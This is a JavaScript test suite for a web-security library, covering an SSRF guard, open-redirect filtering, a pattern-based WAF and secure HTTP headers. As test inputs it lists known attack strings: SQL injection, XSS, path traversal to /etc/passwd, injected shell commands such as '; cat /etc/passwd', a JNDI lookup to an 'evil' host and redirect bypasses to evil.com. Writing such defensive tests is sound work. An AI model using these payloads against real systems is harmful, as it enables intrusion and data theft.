const test = require("node:test");
const assert = require("node:assert");
const http = require("node:http");
const lof = require("../lof.cjs");

const code = (c) => (e) => e instanceof lof.LofError && e.code === c;
const resolver = (map) => async (h) => { if (!map[h]) throw new Error("ENOTFOUND"); return map[h].map((a) => ({ address: a, family: a.includes(":") ? 6 : 4 })); };

// ---------------------------------------------------------------------------------------------- SSRF guard
test("safeOutbound: accepts a public https URL and returns the vetted address", async () => {
  const r = await lof.url.safeOutbound("https://hooks.example.ng/in?x=1", { resolver: resolver({ "hooks.example.ng": ["93.184.216.34"] }) });
  assert.equal(r.address, "93.184.216.34"); assert.equal(r.port, 443);
});

test("safeOutbound: refuses private, loopback, link-local, metadata and mapped addresses", async () => {
  for (const ip of ["10.0.0.5", "127.0.0.1", "169.254.169.254", "172.16.9.9", "192.168.1.1", "100.64.0.1", "0.0.0.0", "224.0.0.1", "::1", "fe80::1", "fc00::1", "fd00:ec2::254", "::ffff:127.0.0.1", "::ffff:a9fe:a9fe", "64:ff9b::7f00:1", "2002:7f00:1::1"]) {
    await assert.rejects(lof.url.safeOutbound("https://x.example.ng/", { resolver: resolver({ "x.example.ng": [ip] }) }), code("ssrf_blocked"), ip);
  }
});

test("safeOutbound: one private answer among public ones is enough to refuse (rebinding)", async () => {
  await assert.rejects(lof.url.safeOutbound("https://x.example.ng/", { resolver: resolver({ "x.example.ng": ["93.184.216.34", "10.0.0.1"] }) }), code("ssrf_blocked"));
});

test("safeOutbound: literal IP forms, credentials, schemes, ports and internal names", async () => {
  for (const u of ["https://127.0.0.1/", "https://[::1]/", "https://2130706433/", "https://0x7f.1/", "https://017700000001/", "https://169.254.169.254/latest/meta-data"]) {
    await assert.rejects(lof.url.safeOutbound(u), code("ssrf_blocked"), u);
  }
  await assert.rejects(lof.url.safeOutbound("https://user:pw@example.ng/"), code("ssrf_blocked"));
  await assert.rejects(lof.url.safeOutbound("http://example.ng/"), code("ssrf_blocked"), "http not in default schemes");
  await assert.rejects(lof.url.safeOutbound("file:///etc/passwd"), code("ssrf_blocked"));
  await assert.rejects(lof.url.safeOutbound("gopher://example.ng/"), code("ssrf_blocked"));
  await assert.rejects(lof.url.safeOutbound("https://example.ng:8443/", { resolver: resolver({ "example.ng": ["93.184.216.34"] }) }), code("ssrf_blocked"));
  await assert.rejects(lof.url.safeOutbound("https://localhost/"), code("ssrf_blocked"));
  await assert.rejects(lof.url.safeOutbound("https://metadata.google.internal/"), code("ssrf_blocked"));
  await assert.rejects(lof.url.safeOutbound("https://nxdomain.example.ng/", { resolver: resolver({}) }), code("ssrf_blocked"));
  await assert.rejects(lof.url.safeOutbound("not a url"), code("invalid_url"));
  await assert.rejects(lof.url.safeOutbound("https://evil.example.org/", { allowHosts: ["*.example.ng"], resolver: resolver({ "evil.example.org": ["93.184.216.34"] }) }), code("ssrf_blocked"));
  assert.equal((await lof.url.safeOutbound("http://a.example.ng:80/", { schemes: ["http", "https"], allowHosts: ["*.example.ng"], resolver: resolver({ "a.example.ng": ["93.184.216.34"] }) })).port, 80);
});

test("isBlockedIp classification", () => {
  for (const [ip, want] of [["8.8.8.8", false], ["1.1.1.1", false], ["2606:4700:4700::1111", false], ["10.1.2.3", true], ["::", true], ["::ffff:8.8.8.8", false], ["not-ip", true]]) assert.equal(lof.url.isBlockedIp(ip), want, ip);
});

test("safeFetch connects to the vetted address (pinned) and never follows redirects", async () => {
  let hostHeader;
  const srv = http.createServer((req, res) => { hostHeader = req.headers.host; if (req.url === "/r") { res.statusCode = 302; res.setHeader("Location", "http://127.0.0.1:1/"); return res.end(); } res.end("pong"); });
  await new Promise((r) => srv.listen(0, "127.0.0.1", r));
  const port = srv.address().port;
  try {
    const r = await lof.url.safeFetch(`http://pinned.example.ng:${port}/`, { schemes: ["http"], ports: [port], allowPrivate: true, resolver: resolver({ "pinned.example.ng": ["127.0.0.1"] }) });
    assert.equal(r.status, 200); assert.equal(r.body.toString(), "pong"); assert.match(hostHeader, /^pinned\.example\.ng/);
    const redir = await lof.url.safeFetch(`http://pinned.example.ng:${port}/r`, { schemes: ["http"], ports: [port], allowPrivate: true, resolver: resolver({ "pinned.example.ng": ["127.0.0.1"] }) });
    assert.equal(redir.status, 302, "returned as is, not followed");
    await assert.rejects(lof.url.safeFetch(`http://pinned.example.ng:${port}/`, { schemes: ["http"], ports: [port], resolver: resolver({ "pinned.example.ng": ["127.0.0.1"] }) }), code("ssrf_blocked"));
  } finally { srv.close(); }
});

// ---------------------------------------------------------------------------------------------- open redirect
test("safeRedirect: same-site paths pass, everything sneaky falls back", () => {
  const ok = (t) => lof.url.safeRedirect(t, ["app.example.ng", "*.example.ng"], "/home");
  assert.equal(ok("/dashboard?tab=1"), "/dashboard?tab=1");
  assert.equal(ok("https://app.example.ng/x"), "https://app.example.ng/x");
  assert.equal(ok("https://sub.example.ng/x"), "https://sub.example.ng/x");
  for (const bad of ["//evil.com", "/\\evil.com", "\\\\evil.com", "https://evil.com", "https://example.ng.evil.com/", "https://evil.com/.example.ng", "javascript:alert(1)", "data:text/html,x", "/%2f/evil.com", "/%5cevil.com", "/%252f/evil.com", "https://user@evil.com@app.example.ng/", "https://app.example.ng@evil.com/", "/\t/evil.com", "/\n/evil.com", " //evil.com", "http:evil.com", "", null, undefined, 5, "/%0d%0aSet-Cookie:a=b", "https://example.ng/"]) {
    assert.equal(ok(bad), "/home", String(bad));
  }
});

// ---------------------------------------------------------------------------------------------- WAF
test("waf: flags classic attack strings in path, query and JSON bodies", () => {
  const hit = (input, type) => { const r = lof.waf.inspect(input, { mode: "block" }); assert.ok(r.findings.some((f) => f.type === type), JSON.stringify(input) + " " + JSON.stringify(r.findings)); return r; };
  assert.equal(hit({ query: { q: "1' OR '1'='1" } }, "sqli").block, true);
  hit({ query: { q: "x' UNION SELECT username,password FROM users--" } }, "sqli");
  hit({ body: { name: "a'; DROP TABLE accounts;--" } }, "sqli");
  hit({ query: "id=1;select%20pg_sleep(5)" }, "sqli");
  hit({ body: { bio: "<script>alert(1)</script>" } }, "xss");
  hit({ body: { bio: "<img src=x onerror=alert(1)>" } }, "xss");
  hit({ query: { u: "javascript:alert(document.cookie)" } }, "xss");
  hit({ path: "/files/../../etc/passwd" }, "traversal");
  hit({ query: { f: "..%2f..%2fwindows%2fwin.ini" } }, "traversal");
  hit({ query: { f: "%252e%252e%252f%252e%252e%252fetc%252fpasswd" } }, "traversal");
  hit({ body: { host: "8.8.8.8; cat /etc/passwd" } }, "cmdi");
  hit({ body: { host: "$(whoami)" } }, "cmdi");
  hit({ headers: { "user-agent": "${jndi:ldap://evil/a}" } }, "jndi");
  hit({ body: { nested: { deep: [{ x: "<script>x</script>" }] } } }, "xss");
});

test("waf: ordinary fintech traffic is not flagged", () => {
  const benign = [
    { query: { q: "O'Brien" } }, { body: { narration: "Payment for select items & services -- thanks" } }, { body: { name: "Chinedu Okafor-Eze", email: "a+b@example.ng" } },
    { query: { sort: "created_at desc", page: "2" } }, { body: { note: "Rent for Jan; Feb and March" } }, { path: "/api/transfers/123" }, { body: { amount_kobo: 250000, to: "0123456789" } },
    { body: { text: "I need to update my details, or reset my PIN" } }, { body: { bio: "I love <3 code and a > b" } },
  ];
  for (const b of benign) { const r = lof.waf.inspect(b, { mode: "block" }); assert.equal(r.block, false, JSON.stringify(b) + JSON.stringify(r.findings)); assert.ok(r.score < 60); }
});

test("waf: modes, threshold and bounds", () => {
  const evil = { query: { q: "<script>x</script>" } };
  assert.equal(lof.waf.inspect(evil, { mode: "report" }).block, false);
  assert.equal(lof.waf.inspect(evil, { mode: "report" }).score >= 60, true);
  assert.equal(lof.waf.inspect(evil, { mode: "off" }).score, 0);
  assert.equal(lof.waf.inspect(evil, { mode: "block", threshold: 100 }).block, false);
  const big = { body: Array.from({ length: 5000 }, (_, i) => "v" + i) };
  assert.doesNotThrow(() => lof.waf.inspect(big, { mode: "block" }));
  const cyc = { a: {} }; cyc.a.b = cyc;
  assert.doesNotThrow(() => lof.waf.inspect({ body: cyc }, { mode: "block" }));
  assert.ok(lof.waf.RULES.length >= 15);
});

// ---------------------------------------------------------------------------------------------- headers
test("headers.secure: nonce CSP, HSTS and the rest", () => {
  const { headers, nonce } = lof.headers.secure({ nonce: "abc123" });
  assert.equal(nonce, "abc123");
  assert.match(headers["Content-Security-Policy"], /script-src 'self' 'nonce-abc123' 'strict-dynamic'/);
  assert.match(headers["Content-Security-Policy"], /object-src 'none'/);
  assert.match(headers["Content-Security-Policy"], /frame-ancestors 'none'/);
  assert.match(headers["Strict-Transport-Security"], /max-age=63072000; includeSubDomains/);
  assert.equal(headers["X-Content-Type-Options"], "nosniff");
  assert.equal(headers["X-Frame-Options"], "DENY");
  assert.ok(headers["Referrer-Policy"] && headers["Permissions-Policy"] && headers["Cross-Origin-Opener-Policy"]);
  const random = lof.headers.secure({});
  assert.match(random.nonce, /^[A-Za-z0-9+/]{22}==$/);
  assert.notEqual(random.nonce, lof.headers.secure({}).nonce);
});

test("headers.secure: overrides, removal, no nonce, and CSP injection refusal", () => {
  const a = lof.headers.secure({ nonce: false, hsts: false, csp: { "img-src": ["'self'", "https://cdn.example.ng"], "upgrade-insecure-requests": null } });
  assert.equal(a.nonce, null); assert.equal(a.headers["Strict-Transport-Security"], undefined);
  assert.match(a.headers["Content-Security-Policy"], /img-src 'self' https:\/\/cdn\.example\.ng/);
  assert.doesNotMatch(a.headers["Content-Security-Policy"], /upgrade-insecure/);
  assert.doesNotMatch(a.headers["Content-Security-Policy"], /nonce-/);
  assert.throws(() => lof.headers.secure({ csp: { "img-src": ["'self'; script-src *"] } }), code("invalid_csp"));
  assert.throws(() => lof.headers.secure({ nonce: "a'; script-src *" }), code("invalid_csp"));
  assert.equal(lof.headers.secure({ frameAncestors: "https://partner.example.ng" }).headers["X-Frame-Options"], undefined);
});
